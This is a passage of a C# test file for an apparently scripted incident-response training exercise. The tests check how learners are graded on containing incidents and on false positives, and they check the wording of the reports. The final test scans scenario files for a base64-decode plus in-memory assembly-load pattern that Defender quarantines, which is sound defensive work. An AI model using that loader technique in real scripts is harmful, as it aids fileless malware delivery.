        Assert.True(inc.DamageDone);
        Assert.False(inc.RpoMet);
        Assert.True(inc.DataExposed);
        var modelAnswer = Play(new[] { i }, ScriptedLearner.ModelAnswer(new[] { i })).Incidents.Single();
        Assert.False(modelAnswer.DamageDone);
        Assert.True(modelAnswer.DataExposed, "the leak had already started before anyone could act: that cost is paid by every order");
    }

    [Theory]
    [InlineData(ContainmentAction.KillProcess, 23400)]
    [InlineData(ContainmentAction.IsolateHost, null)]
    public void Containing_the_authorised_tester_scores_nothing_for_the_control(ContainmentAction how, int? pid)
    {
        var i = One(23);
        var r = Play(new[] { i }, new ScriptedLearner(new[]
        {
            Act(23, LearnerActionKind.Acknowledge, 20),
            Act(23, LearnerActionKind.Contain, 45, how, pid),
        }));
        Assert.Equal(IncidentOutcome.FalsePositiveContained, r.Incidents.Single().Outcome);
        Assert.Equal(1, r.Metrics.FalsePositivesContained);
        Assert.True(r.Grade.Percent < 100);
        var left = Play(new[] { i }, new ScriptedLearner(new[] { Act(23, LearnerActionKind.Acknowledge, 20) }));
        Assert.Equal(IncidentOutcome.FalsePositiveIgnored, left.Incidents.Single().Outcome);
        Assert.True(left.Grade.Percent > r.Grade.Percent);
    }

    [Fact]
    public void A_learner_who_does_nothing_misses_every_mastery_attack()
    {
        var all = Mastery();
        var r = Play(all, null, "Mastery", full: true);
        Assert.Equal(5, r.Metrics.Misses);
        Assert.True(r.Incidents.Single(x => x.Number == 18).DamageDone);
        Assert.True(r.Incidents.Single(x => x.Number == 22).DamageDone);
        Assert.Equal("F", r.Grade.Letter);
    }

    [Fact]
    public void The_report_names_each_incident_and_its_techniques_and_the_scope_record_reaches_the_learner()
    {
        foreach (var i in Mastery())
        {
            string md = ExerciseReportMarkdown.Render(Play(new[] { i }, ScriptedLearner.ModelAnswer(new[] { i })));
            Assert.Contains($"### {i.Number}. {i.Info.Title}", md, StringComparison.Ordinal);
            Assert.Contains("Difficulty: mastery", md, StringComparison.Ordinal);
            Assert.Contains(i.Info.Techniques[0], md, StringComparison.Ordinal);
            Assert.Contains(i.Info.Notice[0], md, StringComparison.Ordinal);
            Assert.DoesNotContain('\u2014', md);
            Assert.DoesNotContain('\u2013', md);
        }
        Assert.Contains("CHG-2291", ExerciseReportMarkdown.Render(Play(new[] { One(23) }, null)), StringComparison.Ordinal);
    }

    [Fact]
    public void Summaries_and_notices_never_give_the_verdict_away()
    {
        foreach (var i in Mastery())
        {
            string text = (i.Info.Summary + " " + string.Join(" ", i.Info.Notice)).ToLowerInvariant();
            Assert.DoesNotContain("this is an attack", text);
            Assert.DoesNotContain("this is benign", text);
            Assert.DoesNotContain("is a false positive", text);
            Assert.DoesNotContain("is not an attack", text);
        }
    }

    [Fact]
    public void No_shipped_education_file_holds_the_in_memory_loader_text_that_Microsoft_Defender_removes()
    {
        // In the 3.10 lab run Defender quarantined incident 19 (Trojan:PowerShell/Powdow) on the text of a download that is decoded
        // from base64 and loaded as an assembly. The incidents need a download cradle for their rules, not that exact text.
        foreach (var f in Directory.GetFiles(TeachingFixtures.RepoFile("Replay", "scenarios"), "*.jsonl", SearchOption.AllDirectories))
        {
            string text = File.ReadAllText(f);
            Assert.False(text.Contains("FromBase64String", StringComparison.OrdinalIgnoreCase) && text.Contains("Assembly]::Load", StringComparison.OrdinalIgnoreCase),
                Path.GetFileName(f) + " holds a base64 decode and an in-memory assembly load, which Defender removes");
        }
    }
}
